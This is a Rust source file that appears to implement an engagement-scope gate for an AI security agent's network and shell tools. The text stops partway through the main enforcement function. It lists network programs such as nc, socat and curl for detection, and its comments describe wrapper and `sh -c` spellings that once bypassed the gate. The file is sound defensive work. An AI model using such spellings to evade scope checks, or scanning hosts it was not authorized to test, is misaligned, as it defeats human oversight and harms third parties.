//! Per-session engagement-scope enforcement, wired in front of every tool call.
//!
//! [`alphacode_security_core::scope_gate`](crate::alphacode_security_core::scope_gate)
//! is the deterministic decision function — "is this host in scope?" — and it is
//! pure: no I/O, no tool registry, no provider, no model. This module is the
//! *wiring* that turns it into a gate rather than a library nobody calls.
//!
//! Why this has to live at the registry rather than inside each tool:
//!
//! * There are more than thirty tools that put bytes on the wire. Wiring scope
//!   into each one means the thirty-first is the one that forgets, and the
//!   thirty-first is a tool that does not exist yet.
//! * `Registry::execute` is the only funnel. The agent loop, the batch
//!   scheduler, the SDK bridge and the harness server all reach the network
//!   through it, so a check here is checkable by a single caller and cannot be
//!   skipped by a subagent.
//! * The decision must not be negotiable from the model side. A tool reading
//!   its own policy would be a policy the model's own arguments can influence;
//!   this gate reads only the session policy and the raw call arguments.
//!
//! Three properties this module is responsible for:
//!
//! 1. **Centralization.** One function, [`enforce_call`], runs in front of every
//!    tool. Tools do not get an opinion.
//! 2. **Fail-closed when an allowlist exists.** If a session declares
//!    in-scope targets and enforcement is on, a target matching no rule is
//!    denied. Without an allowlist there is nothing to fail closed against, so
//!    only explicit exclusions are enforced — that keeps ordinary coding
//!    sessions, which never declare a scope, completely unaffected.
//! 3. **Redirects cannot widen the engagement.** [`check_redirect`] re-evaluates
//!    every hop against the same policy, so an allowed origin cannot redirect
//!    the agent into an out-of-scope host.

use std::collections::HashMap;
use std::path::Path;
use std::sync::Arc;
use std::sync::atomic::{AtomicUsize, Ordering};
use std::sync::{LazyLock, RwLock as StdRwLock};

use serde_json::Value;

use crate::alphacode_command_risk::{SHELL_COMMANDS, WRAPPER_COMMANDS, WRAPPER_FLAGS_WITH_VALUES};
use crate::alphacode_security_core::probe_runtime::HostRateLimiter;
use crate::alphacode_security_core::scope_gate::{ScopeDecision, ScopePolicy};
use crate::tool::ToolContext;

/// Per-session scope policy plus the sticky decision cache.
#[derive(Clone, Debug, Default)]
struct SessionScopeState {
    /// Absent means "no engagement scope installed" — every network tool is
    /// allowed through (subject to its own SSRF guard). Present means the
    /// centralized gate applies to every network tool call in this session.
    policy: Option<ScopePolicy>,
    /// Cache of raw target -> decision so repeat probes of the same host do not
    /// re-parse rules. The cache is bounded to prevent unbounded growth on a
    /// long recon run.
    decisions: HashMap<String, ScopeDecision>,
    /// Live network permits for this session (rate/concurrency budget).
    permits: SessionPermits,
    /// Per-host pacing for this session, built from the installed policy
    /// (policy rate as the default profile, plus explicit per-host
    /// profiles). Rebuilt whenever the policy changes, so a new rate does
    /// not keep waiting on buckets accrued under the old one.
    host_limiter: Arc<HostRateLimiter>,
}

/// Rate/concurrency budget for network tools, keyed by session.
#[derive(Clone, Debug, Default)]
struct SessionPermits {
    /// Number of network calls currently in flight for this session.
    in_flight: usize,
    /// The earliest instant at which the *next* admission may start.
    ///
    /// This is a reservation, not a record of the previous admission. Two
    /// concurrent callers that both read "last admitted at T" would both compute
    /// the same wait, sleep together, and be admitted together — the declared
    /// rate was only honoured for strictly serial callers. Reserving the next
    /// slot while holding the write lock makes the spacing hold under
    /// concurrency, which is the case `max_rate_rps` exists for.
    next_admission: Option<std::time::Instant>,
}

static SESSION_SCOPES: LazyLock<StdRwLock<HashMap<String, SessionScopeState>>> =
    LazyLock::new(|| StdRwLock::new(HashMap::new()));

/// A process-wide counter of in-flight network permits across *all* sessions.
///
/// This is the global concurrency budget the engagement rules declare: even a
/// swarm of parallel subagents cannot exceed it, so a single session cannot
/// accidentally saturate a target's rate limit by spawning many workers.
static GLOBAL_IN_FLIGHT: AtomicUsize = AtomicUsize::new(0);

/// Small bounded decision cache. 4096 entries covers a realistic recon session
/// (reddit-scale asset lists) while staying tiny.
///
/// The bound is enforced by evicting a *single* entry when a new decision
/// would exceed it (see [`cache_decision`]), not by clearing the whole map:
/// the previous clear-on-overflow was a cache cliff — the first target past
/// 4096 discarded every cached verdict at once, so a long recon run fell off
/// a performance ledge (every subsequent known host was re-decided against
/// the policy) and, worse, the cliff was silent, so the run simply got
/// slower at exactly the scale the cache exists for. Decisions are a pure
/// function of the installed policy, and `set_session_scope` already clears
/// the map when the policy changes, so evicting one arbitrary entry can
/// never resurrect a stale verdict — the worst case is one re-decision.
const MAX_CACHED_DECISIONS: usize = 4096;
/// Default global network concurrency cap when no scope is configured. Kept
/// high enough that ordinary multi-tool sessions are not throttled.
const DEFAULT_GLOBAL_MAX_CONCURRENT: usize = 64;

/// Tool classes whose input is (or contains) a network target.
///
/// Deliberate exclusion: `websearch` is *not* a network tool for scope
/// purposes. A search call contacts the search *provider*, not the
/// engagement target — the query terms leave for the provider's API, but no
/// request reaches any host the engagement is about, so there is no target
/// to gate and no per-target pacing to apply. Hosts that surface in search
/// *results* are gated later, when a network tool here actually contacts
/// them. (W-19)
pub(crate) fn is_network_tool(tool: &str) -> bool {
    matches!(
        tool,
        "webfetch"
            | "ctf_web_recon"
            | "httpflow"
            | "scrapling"
            | "dalfox"
            | "sqlmap"
            | "feroxbuster"
            | "gobuster"
            | "katana"
            | "nikto"
            | "cariddi"
            | "gospider"
            | "hakrawler"
            | "corsy"
            | "crlfuzz"
            | "httpx"
            | "httprobe"
            | "ffuf"
            | "nuclei"
            | "nmap"
            | "naabu"
            | "dnsx"
            | "meg"
            | "subfinder"
            | "amass"
            | "assetfinder"
            | "gau"
            | "waybackurls"
            | "kxss"
            | "qsreplace"
            | "gf"
    )
}

/// Programs that can put bytes on the wire when run through the `bash` tool.
///
/// `bash` is not in [`is_network_tool`] because most shell commands are local
/// (`cargo test`, `git status`, `rg`), and gating those would be false friction
/// in every scoped session. Instead each command segment's program is matched
/// here, and only network segments are checked.
const SHELL_NETWORK_PROGRAMS: &[&str] = &[
    "curl",
    "curl.exe",
    "wget",
    "wget.exe",
    "nc",
    "ncat",
    "netcat",
    "socat",
    "ssh",
    "scp",
    "sftp",
    "ftp",
    "telnet",
    "dig",
    "nslookup",
    "host",
    "ping",
    "tracert",
    "traceroute",
    "openssl",
    "httpx",
    "httprobe",
    "nuclei",
    "nmap",
    "naabu",
    "ffuf",
    "feroxbuster",
    "gobuster",
    "nikto",
    "sqlmap",
    "dalfox",
    "katana",
    "gospider",
    "hakrawler",
    "subfinder",
    "amass",
    "assetfinder",
    "dnsx",
    "gau",
    "waybackurls",
    "meg",
    "kxss",
    "qsreplace",
    "cariddi",
    "corsy",
    "crlfuzz",
    "gf",
];

/// Flags whose following token is a value, not a destination.
///
/// Without this table `curl -H 'Accept: */*' https://in-scope.test` would treat
/// the header value as a candidate target and `curl -o out.html URL` would treat
/// the local output path as one. Over-collecting values only causes false
/// denials, so the table stays explicit and the fallback stays conservative.
const SHELL_VALUE_FLAGS: &[&str] = &[
    "-H",
    "--header",
    "-d",
    "--data",
    "--data-raw",
    "--data-binary",
    "--data-urlencode",
    "-X",
    "--request",
    "-u",
    "--user",
    "-b",
    "--cookie",
    "-c",
    "--cookie-jar",
    "-o",
    "--output",
    "-w",
    "--write-out",
    "-A",
    "--user-agent",
    "-e",
    "--referer",
    "-F",
    "--form",
    "-T",
    "--upload-file",
    "-x",
    "--proxy",
    "-m",
    "--max-time",
    "--connect-timeout",
    "-t",
    "--threads",
    "-p",
    "--ports",
    "--wordlist",
    "-r",
    "--rate-limit",
    "-rl",
    "-timeout",
    "-concurrency",
    "--concurrency",
    "--output-dir",
];

/// Flags naming a file whose lines are destinations (`httpx -l targets.txt`).
const SHELL_LIST_FLAGS: &[&str] = &["-l", "--list", "-iL", "-list"];

/// Whether a tool runs caller-supplied shell commands.
pub(crate) fn is_shell_tool(tool: &str) -> bool {
    matches!(tool, "bash")
}

/// Install (or replace) the engagement scope for a session. Pass `None` to
/// remove enforcement entirely for a session (used when a session is not in
/// bug-bounty mode).
pub fn set_session_scope(session_id: &str, policy: Option<ScopePolicy>) {
    let mut scopes = SESSION_SCOPES.write().unwrap_or_else(|p| p.into_inner());
    // W-04: uninstalling a scope that was never installed must not create a
    // state entry just to hold `None`. Entries live for the whole process
    // unless `clear_session_scope` runs, so a `None` install for an unknown
    // session would leak one map entry per such session forever. Behaviour
    // is unchanged: with no entry, `session_scope_policy` returns `None`
    // and `session_host_limiter` falls back to the same default limiter an
    // entry with `policy: None` would have built.
    if policy.is_none() && !scopes.contains_key(session_id) {
        return;
    }
    let entry = scopes.entry(session_id.to_string()).or_default();
    entry.host_limiter = Arc::new(
        policy
            .as_ref()
            .map(ScopePolicy::host_rate_limiter)
            .unwrap_or_default(),
    );
    entry.policy = policy;
    // A policy change invalidates cached decisions so stale allow/deny results
    // cannot survive an updated config.
    entry.decisions.clear();
    // In-flight accounting stays (those calls are still running), but the
    // admission schedule belongs to the *old* rate and must not delay the new
    // one. Without this, switching from 1 req/s to a higher rate would keep
    // waiting on a reservation made under the previous policy.
    entry.permits.next_admission = None;
}

/// Remove a session's scope state entirely.
///
/// Production teardown: `handle_client` in
/// `crate::alphacode_app_core::server::client_lifecycle` calls this when a
/// client connection ends, so per-session entries do not accumulate for the
/// life of the server process (W-04).
pub fn clear_session_scope(session_id: &str) {
    SESSION_SCOPES
        .write()
        .unwrap_or_else(|p| p.into_inner())
        .remove(session_id);
}

/// Test-only view of whether the session map currently holds an entry.
#[cfg(test)]
fn session_scope_entry_present(session_id: &str) -> bool {
    SESSION_SCOPES
        .read()
        .unwrap_or_else(|p| p.into_inner())
        .contains_key(session_id)
}

/// Resolve the current policy for a session.
pub fn session_scope_policy(session_id: &str) -> Option<ScopePolicy> {
    SESSION_SCOPES
        .read()
        .unwrap_or_else(|p| p.into_inner())
        .get(session_id)
        .and_then(|s| s.policy.clone())
}

/// Resolve the per-host pacing limiter for a session. Sessions without
/// installed scope state get a process-wide default limiter (1 req/s,
/// burst 1 per host) — the behaviour the hardcoded limiter had before
/// profiles existed — so a guarded session that never installed a policy
/// is paced exactly as it was.
pub fn session_host_limiter(session_id: &str) -> Arc<HostRateLimiter> {
    static DEFAULT_LIMITER: LazyLock<Arc<HostRateLimiter>> =
        LazyLock::new(|| Arc::new(HostRateLimiter::default()));
    SESSION_SCOPES
        .read()
        .unwrap_or_else(|p| p.into_inner())
        .get(session_id)
        .map(|state| state.host_limiter.clone())
        .unwrap_or_else(|| DEFAULT_LIMITER.clone())
}

/// Extract the best single target for a scope check from raw tool input.
/// Returns `None` for tools with no obvious single URL (batch tools, list-file
/// tools, local file tools). The registry-level gate only needs *a* target;
/// per-tool enforcement re-checks each real hostname at execution time.
/// Input keys whose value names a network target.
const TARGET_KEYS: &[&str] = &[
    "url",
    "urls",
    "uri",
    "link",
    "href",
    "target_url",
    "request_url",
    "target",
    "targets",
    "host",
    "hosts",
    "hostname",
    "domain",
    "resource",
    "location",
    "site",
    "website",
    "page",
    "u",
    "t",
    "d",
];

/// Input keys whose value is a local file containing targets.
///
/// Recon is usually driven from a list file (`httpx -l targets.txt`), so a gate
/// that only reads inline arguments sees no target at all and waves the call
/// through. The file is opened at gate time, bounded, so its contents are held
/// to the same policy as inline targets.
const TARGET_FILE_KEYS: &[&str] = &["list", "input", "f", "input_file", "target_file"];

/// Lines read from a target-list file. A larger file is bulk work the gate
/// should not second-guess line by line; the head is checked and the remainder
/// is the caller's responsibility.
const MAX_TARGET_FILE_LINES: usize = 2048;

/// Bytes read from a target-list file.
const MAX_TARGET_FILE_BYTES: u64 = 1 << 20;

/// Marker appended to a truncated target list so the gate fails closed instead
/// of treating an unscanned tail as empty.
///
/// A sentinel cannot collide with a real target: hostnames may not contain `<`
/// or `>`, and a URL containing them would be percent-encoded by the time a
/// scanner read it.
const SCOPE_TRUNCATED_SENTINEL: &str = "<scope:truncated>";

/// Whether a raw argument value looks like a network target.
///
/// Guards the short key aliases (`u`, `t`, `d`), which several tools use for
/// unrelated things: `katana`'s old `d` field was a depth integer, and treating
/// `3` as a host would deny a call that never left the machine.
fn looks_like_target(value: &str) -> bool {
    let trimmed = value.trim();
    if trimmed.is_empty() || trimmed.contains(char::is_whitespace) {
        return false;
    }
    if trimmed.contains("://") {
        return true;
    }
    // A bare hostname or IP has a dot or a colon. A filesystem path has a dot
    // too, so separators are what actually distinguish the two.
    (trimmed.contains('.') || trimmed.contains(':'))
        && !trimmed.contains('/')
        && !trimmed.contains('\\')
}

/// Every target a call names: inline arguments first, then target-list files.
///
/// The gate evaluates each entry. Checking only the first is what let
/// `{"targets": ["in-scope.test", "out-of-scope.test"]}` through, which is the
/// ordinary shape of a recon call rather than an exotic one.
pub(crate) fn all_targets_from_input(tool: &str, input: &Value) -> Vec<String> {
    let _ = tool;
    let Some(obj) = input.as_object() else {
        return Vec::new();
    };
    let mut targets: Vec<String> = Vec::new();

    for (key, value) in obj {
        let lower = key.to_ascii_lowercase();
        if TARGET_FILE_KEYS.contains(&lower.as_str()) {
            if let Some(path) = value.as_str() {
                targets.extend(targets_from_file(path));
            }
            continue;
        }
        if !TARGET_KEYS.contains(&lower.as_str()) {
            continue;
        }
        collect_target_values(value, &mut targets);
    }

    targets.sort();
    targets.dedup();
    targets
}

fn collect_target_values(value: &Value, out: &mut Vec<String>) {
    match value {
        Value::String(s) => {
            if looks_like_target(s) {
                out.push(s.trim().to_string());
            }
        }
        Value::Array(items) => {
            for item in items {
                collect_target_values(item, out);
            }
        }
        Value::Object(map) => {
            for (key, nested) in map {
                let lower = key.to_ascii_lowercase();
                if TARGET_KEYS.contains(&lower.as_str())
                    || TARGET_FILE_KEYS.contains(&lower.as_str())
                {
                    collect_target_values(nested, out);
                }
            }
        }
        _ => {}
    }
}

/// Read a target-list file, bounded.
///
/// An unreadable path contributes no targets: the tool itself will fail on it,
/// and failing the gate on a file the tool never opens would block valid calls.
///
/// Truncation is *not* silent. The gate is handed [`SCOPE_TRUNCATED_SENTINEL`]
/// so it can escalate; treating the cap as "the rest may be anything, let the
/// tool decide" would let a recon list place every out-of-scope host after line
/// [`MAX_TARGET_FILE_LINES`] and reach it.
fn targets_from_file(path: &str) -> Vec<String> {
    let trimmed = path.trim();
    if trimmed.is_empty() || trimmed == "-" {
        return Vec::new();
    }
    let Ok(file) = std::fs::File::open(trimmed) else {
        return Vec::new();
    };
    let reader = std::io::BufReader::new(file);
    let reader = std::io::Read::take(reader, MAX_TARGET_FILE_BYTES);
    let mut out = Vec::new();
    let mut truncated = false;
    for line in std::io::BufRead::lines(reader) {
        let Ok(line) = line else {
            // A read error mid-file leaves the remainder unknown, exactly like
            // hitting the cap.
            truncated = true;
            break;
        };
        if out.len() >= MAX_TARGET_FILE_LINES {
            truncated = true;
            break;
        }
        let line = line.trim();
        if line.is_empty() || line.starts_with('#') {
            continue;
        }
        out.push(line.to_string());
    }
    if truncated {
        out.push(SCOPE_TRUNCATED_SENTINEL.to_string());
    }
    out
}

fn target_list_truncated_message(tool: &str) -> String {
    format!(
        "Engagement scope block: `{tool}` was given a target list longer than the \
         scope gate scans ({MAX_TARGET_FILE_LINES} targets / {MAX_TARGET_FILE_BYTES} bytes), \
         so part of it could not be checked against the authorized scope. \
         Split the list into smaller files, or narrow the scope so the whole list is \
         in-scope, and retry."
    )
}

/// Marker returned when a shell segment's destination is only known at run
/// time (for example `curl "$TARGET"` or `curl $(cat url.txt)`).
///
/// Refusing these is the fail-closed choice: the gate cannot decide whether the
/// destination is in scope, and "unknown" must not silently mean "allowed".
const SHELL_DYNAMIC_TARGET: &str = "<shell:dynamic-target>";

/// Whether a word is a shell expansion whose value is not statically knowable.
fn is_dynamic_word(word: &str) -> bool {
    if word.contains("$(") || word.contains('`') || word.contains('$') {
        return true;
    }
    // Windows `cmd.exe` expands `%NAME%`. Require the closing delimiter so a
    // literal percent in a URL-encoded path (`/a%20b`) is not mistaken for one.
    match (word.find('%'), word.rfind('%')) {
        (Some(first), Some(last)) if last > first + 1 => {
            let name = &word[first + 1..last];
            !name.is_empty()
                && name
                    .chars()
                    .all(|c| c.is_ascii_alphanumeric() || c == '_' || c == '-')
        }
        _ => false,
    }
}

/// Tools that reach the network through a destination field but are deliberately
/// *not* classified as scanners.
///
/// They are excluded from [`is_network_tool`] because that predicate also drives
/// request pacing and probe-burst accounting: `open report.pdf` is a local file
/// operation and must not consume a network permit or be delayed by
/// `max_rate_rps`. Scope enforcement still applies to the network destination
/// when one is actually present.
const DESTINATION_URL_TOOLS: &[&str] = &["browser", "open"];

/// Network URLs a destination-field tool would actually load.
///
/// Only absolute `http`/`https`/`ws`/`wss` URLs count. A local path, a `file:`
/// URL or a `mailto:` target opens nothing on the network and must not be gated.
fn destination_urls(input: &Value) -> Vec<String> {
    let mut urls = Vec::new();
    let Some(object) = input.as_object() else {
        return urls;
    };
    for key in ["url", "target", "uri", "href", "link"] {
        let Some(value) = object.get(key).and_then(Value::as_str) else {
            continue;
        };
        let Ok(parsed) = url::Url::parse(value.trim()) else {
            continue;
        };
        if matches!(parsed.scheme(), "http" | "https" | "ws" | "wss") {
            urls.push(value.trim().to_string());
        }
    }
    urls
}

// Wrapper programs that run another program as one of their arguments are
// unwrapped before classification, using [`WRAPPER_COMMANDS`] from
// `alphacode_command_risk` — the single source of truth both gates read.
// Without unwrapping, the *wrapper* is the segment's program, it is not in
// [`SHELL_NETWORK_PROGRAMS`], and the segment is waved through:
// `env curl https://out-of-scope.test`,
// `sudo nuclei -u https://out-of-scope.test`, `timeout 10 curl ...` and
// `xargs curl ...` were all complete scope bypasses. (This module used to
// carry its own copy of the table; the copies could drift, so there is now
// exactly one list, and a drift test below pins the shared behaviour.)
//
// Wrapper options that consume the following word as their value likewise
// come from [`WRAPPER_FLAGS_WITH_VALUES`] (`nice -n 10`, `sudo -u nobody`,
// `timeout -s KILL`).

/// Extra value-taking flags for `xargs`, whose grammar the generic table
/// does not cover (`xargs -I {} curl ...`, `xargs -P 4 curl ...`). `-I`'s
/// replacement string in particular must be consumed, or it is mistaken
/// for the wrapped program.
const XARGS_FLAGS_WITH_VALUES: &[&str] = &[
    "-I",
    "-i",
    "-n",
    "-P",
    "-L",
    "-s",
    "-E",
    "-d",
    "--max-args",
    "--max-procs",
    "--max-chars",
    "--replace",
    "--delimiter",
    "--eof",
];

/// Whether `program` is a shell or string evaluator whose real program is
/// the *contents* of an inline `-c` / `-Command` string, so the string is
/// re-parsed as a command line of its own: `sh -c 'nuclei -u
/// https://evil.test'` names its destination inside the quotes, and a gate
/// that only looks at the outer segment sees a program (`sh`) that is not a
/// network program.
///
/// The list is [`SHELL_COMMANDS`] from `alphacode_command_risk` (the single
/// source of truth) minus `source`: `source` runs a *file*, not an inline
/// string, so there is no script text on the command line to re-parse.
fn is_shell_script_program(program: &str) -> bool {
    program != "source" && SHELL_COMMANDS.contains(&program)
}

/// Deepest wrapper/shell nesting the gate will unwrap before giving up.
/// `sh -c 'sh -c ...'` chains are legitimate to a couple of levels; past
/// this the destination is treated as unknown rather than chased forever.
const MAX_SHELL_NESTING_DEPTH: usize = 4;

/// Whether a word is a `NAME=value` environment assignment rather than a
/// word, mirroring `alphacode_command_risk::is_assignment`: the name must
/// be a valid shell identifier, so a path argument like `a=b.txt` is not
/// swallowed.
fn is_shell_assignment(word: &str) -> bool {
    let Some((name, _)) = word.split_once('=') else {
        return false;
    };
    let mut chars = name.chars();
    let Some(first) = chars.next() else {
        return false;
    };
    (first.is_ascii_alphabetic() || first == '_')
        && chars.all(|c| c.is_ascii_alphanumeric() || c == '_')
}

/// The program name without its directory, lowercased — the same
/// normalisation `alphacode_command_risk::Token::basename` applies.
fn shell_program_name(word: &str) -> String {
    word.rsplit(['/', '\\'])
        .next()
        .unwrap_or(word)
        .to_ascii_lowercase()
}

/// Whether `word` is a flag that names the *target* for `program`, as
/// opposed to a value flag.
///
/// [`SHELL_VALUE_FLAGS`] is shared across programs, and its `-u` entry is
/// curl's `--user` credential flag. For the scanners below `-u` is the
/// destination itself (`nuclei -u URL`, `sqlmap -u URL`, `dalfox -u URL`),
/// so treating it as a value flag would consume and discard exactly the
/// target the gate exists to check.
fn is_shell_target_flag(program: &str, word: &str) -> bool {
    if matches!(word, "-target" | "--target" | "--target-url" | "--url") {
        return true;
    }
    word == "-u"
        && matches!(
            program,
            "nuclei" | "dalfox" | "sqlmap" | "kxss" | "crlfuzz" | "corsy" | "katana" | "httpx"
        )
}

/// Network destinations named by one shell command line.
///
/// Only segments whose program is in [`SHELL_NETWORK_PROGRAMS`] contribute, so
/// ordinary local shell work is never gated. Within such a segment:
///
/// * `-l`/`--list` reads the named file with the same bounds as
///   [`targets_from_file`], resolved against the session working directory
///   because that is the directory the tool itself runs in;
/// * tokens consumed by [`SHELL_VALUE_FLAGS`] are data (headers, bodies, output
///   paths, credentials) and contribute nothing;
/// * a remaining operand that resolves to an existing local file is a file
///   operand (`ssh -i key`, `curl --data @body.json`), not a host;
/// * an unexpanded shell variable or command substitution in an operand is
///   reported as [`SHELL_DYNAMIC_TARGET`].
///
/// The program is found the way `alphacode_command_risk` finds it: leading
/// `VAR=value` assignments are stripped, wrapper programs
/// ([`WRAPPER_COMMANDS`]: `env`, `xargs`, `nohup`, `time`, `sudo`, …)
/// are unwrapped together with their own flags and operands, and a shell's
/// `-c` script (`sh -c '...'`, `eval ...`; see [`is_shell_script_program`]) is
/// re-parsed as a command line. Checking only the literal first word let
/// every one of those spellings carry a network program past this gate.
pub(crate) fn shell_network_targets(command: &str, working_dir: Option<&Path>) -> Vec<String> {
    let mut targets = Vec::new();
    collect_command_targets(command, working_dir, &mut targets, 0);
    targets.sort();
    targets.dedup();
    targets
}

/// Collect the targets of every segment of one command line, recursing
/// into shell `-c` scripts up to [`MAX_SHELL_NESTING_DEPTH`].
fn collect_command_targets(
    command: &str,
    working_dir: Option<&Path>,
    targets: &mut Vec<String>,
    depth: usize,
) {
    if depth > MAX_SHELL_NESTING_DEPTH {
        return;
    }
    for segment in crate::alphacode_command_risk::split_segments(command) {
        let words: Vec<&str> = segment
            .iter()
            .filter(|token| !token.is_operator && !token.is_truncating_redirect_target)
            .map(|token| token.text.as_str())
            .collect();
        collect_segment_targets(&words, working_dir, targets, depth);
    }
}

/// Collect the targets of one already-tokenized segment, after stripping
/// assignments and unwrapping wrappers and shell `-c` scripts.
fn collect_segment_targets(
    words: &[&str],
    working_dir: Option<&Path>,
    targets: &mut Vec<String>,
    depth: usize,
) {
    // Skip leading environment assignments (`FOO=bar curl ...`).
    let mut idx = 0;
    while idx < words.len() && is_shell_assignment(words[idx]) {
        idx += 1;
    }

    // Unwrap wrapper programs (`sudo`, `env`, `xargs`, ...) so the network
    // program underneath is the one classified — the same loop shape as
    // `alphacode_command_risk::assess_segment`: skip the wrapper, its
    // flags, the values those flags take, any `VAR=value` assignments it
    // carries (`env FOO=1 curl ...`), and bare-number operands of the
    // wrapper itself (`timeout 5 curl ...`), then re-check what is left,
    // which may be another wrapper (`nohup timeout 5 curl ...`).
    loop {
        let Some(&word) = words.get(idx) else {
            return;
        };
        let wrapper = shell_program_name(word);
        if !WRAPPER_COMMANDS.contains(&wrapper.as_str()) {
            break;
        }
        idx += 1;
        while idx < words.len() {
            let word = words[idx];
            if is_shell_assignment(word) {
                idx += 1;
                continue;
            }
            if word == "--" {
                idx += 1;
                break;
            }
            if word.starts_with('-') && word.len() > 1 {
                // `su -c '<script>'` runs a shell script, not a program
                // named by the following word; re-parse the script.
                if wrapper == "su" && word == "-c" {
                    if let Some(script) = words.get(idx + 1) {
                        collect_command_targets(script, working_dir, targets, depth + 1);
                    }
                    return;
                }
                idx += 1;
                if WRAPPER_FLAGS_WITH_VALUES.contains(&word)
                    || (wrapper == "xargs" && XARGS_FLAGS_WITH_VALUES.contains(&word))
                {
                    // The flag's value is the next word; skip it too.
                    idx += 1;
                }
                continue;
            }
            // A bare number is an operand of the wrapper itself
            // (`timeout 5`, `nice -n 10` already handled above), not the
            // program to run.
            if word.chars().all(|c| c.is_ascii_digit() || c == '.') {
                idx += 1;
                continue;
            }
            break;
        }
    }

    let Some(&word) = words.get(idx) else {
        return;
    };
    let program = shell_program_name(word);
    idx += 1;

    // A shell's destination lives inside its `-c` script. Re-parse the
    // script as a command line; a shell with no inline script (`sh
    // script.sh`, an interactive shell) names no static destination.
    if is_shell_script_program(&program) {
        if program == "eval" {
            let script = words[idx..].join(" ");
            if !script.is_empty() {
                collect_command_targets(&script, working_dir, targets, depth + 1);
            }
            return;
        }
        for (offset, flag) in words[idx..].iter().enumerate() {
            let is_script_flag = *flag == "-c"
                || *flag == "-Command"
                || flag.eq_ignore_ascii_case("/c")
                || (flag.len() > 2
                    && flag.starts_with('-')
                    && !flag.starts_with("--")
                    && flag[1..].chars().all(|c| c.is_ascii_alphabetic())
                    && flag[1..].contains('c'));
            if is_script_flag {
                if let Some(script) = words[idx..].get(offset + 1) {
                    collect_command_targets(script, working_dir, targets, depth + 1);
                }
                return;
            }
            if !flag.starts_with('-') {
                // The first non-flag word is a script *file*; its contents
                // are not read by this gate.
                return;
            }
        }
        return;
    }

    if !SHELL_NETWORK_PROGRAMS.contains(&program.as_str()) {
        return;
    }

    let mut after_separator = false;
    while idx < words.len() {
        let word = words[idx];
        idx += 1;
        if !after_separator {
            if word == "--" {
                after_separator = true;
                continue;
            }
            if SHELL_LIST_FLAGS.contains(&word) {
                if let Some(path) = words.get(idx) {
                    targets.extend(read_target_list(path, working_dir));
                    idx += 1;
                }
                continue;
            }
            if is_shell_target_flag(&program, word) {
                if let Some(target) = words.get(idx) {
                    push_shell_operand(target, working_dir, targets);
                    idx += 1;
                }
                continue;
            }
            if SHELL_VALUE_FLAGS.contains(&word) {
                idx += 1;
                continue;
            }
            if word.starts_with('-') {
                continue;
            }
        }
        push_shell_operand(word, working_dir, targets);
    }
}

fn push_shell_operand(operand: &str, working_dir: Option<&Path>, targets: &mut Vec<String>) {
    let trimmed = operand.trim();
    if trimmed.is_empty() {
        return;
    }
    if is_dynamic_word(trimmed) {
        targets.push(SHELL_DYNAMIC_TARGET.to_string());
        return;
    }
    // `ssh user@host` names the destination in the authority part.
    let candidate = if trimmed.contains("://") {
        trimmed
    } else if let Some((_, host)) = trimmed.rsplit_once('@') {
        host
    } else {
        trimmed
    };
    if !looks_like_target(candidate) {
        return;
    }
    // A token that names an existing local file is a file argument (identity
    // file, request body, wordlist), not a host. Prefer the evidence on disk
    // over guessing from the spelling: `key.pem` and `api.example.com` are
    // indistinguishable by shape alone.
    if !candidate.contains("://") {
        let local = match working_dir {
            Some(base) => base.join(candidate),
            None => std::path::PathBuf::from(candidate),
        };
        if local.is_file() {
            return;
        }
    }
    targets.push(candidate.trim_start_matches("//").to_string());
}

/// Read a target list named on a shell command line, resolved the way the tool
/// itself would resolve it (relative to the session working directory).
fn read_target_list(path: &str, working_dir: Option<&Path>) -> Vec<String> {
    let candidate = std::path::Path::new(path.trim());
    let resolved = match working_dir {
        Some(base) if candidate.is_relative() => base.join(candidate),
        _ => candidate.to_path_buf(),
    };
    targets_from_file(&resolved.to_string_lossy())
}

fn denied_message(tool: &str, target: &str, reason: &str) -> String {
    format!(
        "Engagement scope block: `{tool}` would contact `{target}` but it is outside the \
         authorized scope for this session ({reason}). Out-of-scope testing is not permitted. \
         If this target should be tested, add it to the engagement scope first."
    )
}

fn unmatched_message(tool: &str, target: &str) -> String {
    format!(
        "Engagement scope block: `{tool}` would contact `{target}`, which matches no \
         in-scope rule for this session. This engagement is fail-closed, so an unmatched \
         target is refused. Add `{target}` to the engagement scope first."
    )
}

fn dynamic_shell_target_message(tool: &str) -> String {
    format!(
        "Engagement scope block: `{tool}` would run a network command whose destination is \
         only known when the shell expands it (a variable or command substitution). The scope \
         gate cannot verify an unknown destination, so it is refused rather than assumed \
         in-scope. Write the target literally, or run the request through `webfetch`/`httpflow`."
    )
}

/// Cache the decision for a target under a session, bounded.
///
/// Overflow evicts exactly one entry (an arbitrary one — `HashMap` order,
/// so no bookkeeping is kept for LRU) rather than clearing the map. See
/// [`MAX_CACHED_DECISIONS`] for why clear-on-overflow was a cliff and why
/// single-entry eviction is safe here: a decision depends only on the
/// installed policy, and installing a policy clears the whole cache, so an
/// evicted entry that is needed again is simply recomputed to the same
/// verdict. The bound still holds exactly: the map never exceeds
/// [`MAX_CACHED_DECISIONS`] entries.
fn cache_decision(session_id: &str, target: String, decision: ScopeDecision) {
    let mut scopes = SESSION_SCOPES.write().unwrap_or_else(|p| p.into_inner());
    if let Some(state) = scopes.get_mut(session_id) {
        if state.decisions.len() >= MAX_CACHED_DECISIONS
            && !state.decisions.contains_key(&target)
            && let Some(victim) = state.decisions.keys().next().cloned()
        {
            state.decisions.remove(&victim);
        }
        state.decisions.insert(target, decision);
    }
}

/// Evaluate one raw target under the session policy. Returns the cached
/// decision when available, else computes and caches it.
fn evaluate_target(session_id: &str, target: &str) -> ScopeDecision {
    // Cache lookup.
    {
        let scopes = SESSION_SCOPES.read().unwrap_or_else(|p| p.into_inner());
        if let Some(state) = scopes.get(session_id)
            && let Some(prev) = state.decisions.get(target)
        {
            return prev.clone();
        }
    }
    let Some(policy) = session_scope_policy(session_id) else {
        return ScopeDecision::Pending;
    };
    let decision = crate::alphacode_security_core::scope_gate::decide(&policy, target);
    cache_decision(session_id, target.to_string(), decision.clone());
    decision
}

/// Centralized gate: decide whether `tool` may run for the given inputs under
/// the session's engagement scope.
///
/// This is called from `Registry::execute` before any per-tool code runs. It is
/// a no-op when the session has no scope policy installed (ordinary sessions).
/// The function is synchronous on purpose: the existing registry wiring calls
/// it without `.await`, and scope evaluation is pure and fast.
pub(crate) fn enforce_call(ctx: &ToolContext, tool: &str, input: &Value) -> Result<(), String> {
    // No scope installed: nothing to enforce. This is the ordinary coding
    // session, and it must be completely unaffected.
    let Some(policy) = session_scope_policy(&ctx.session_id) else {
        return Ok(());
    };
    // Only network-capable tools and caller-supplied shell commands are
    // subject to the gate.
    let shell = is_shell_tool(tool);
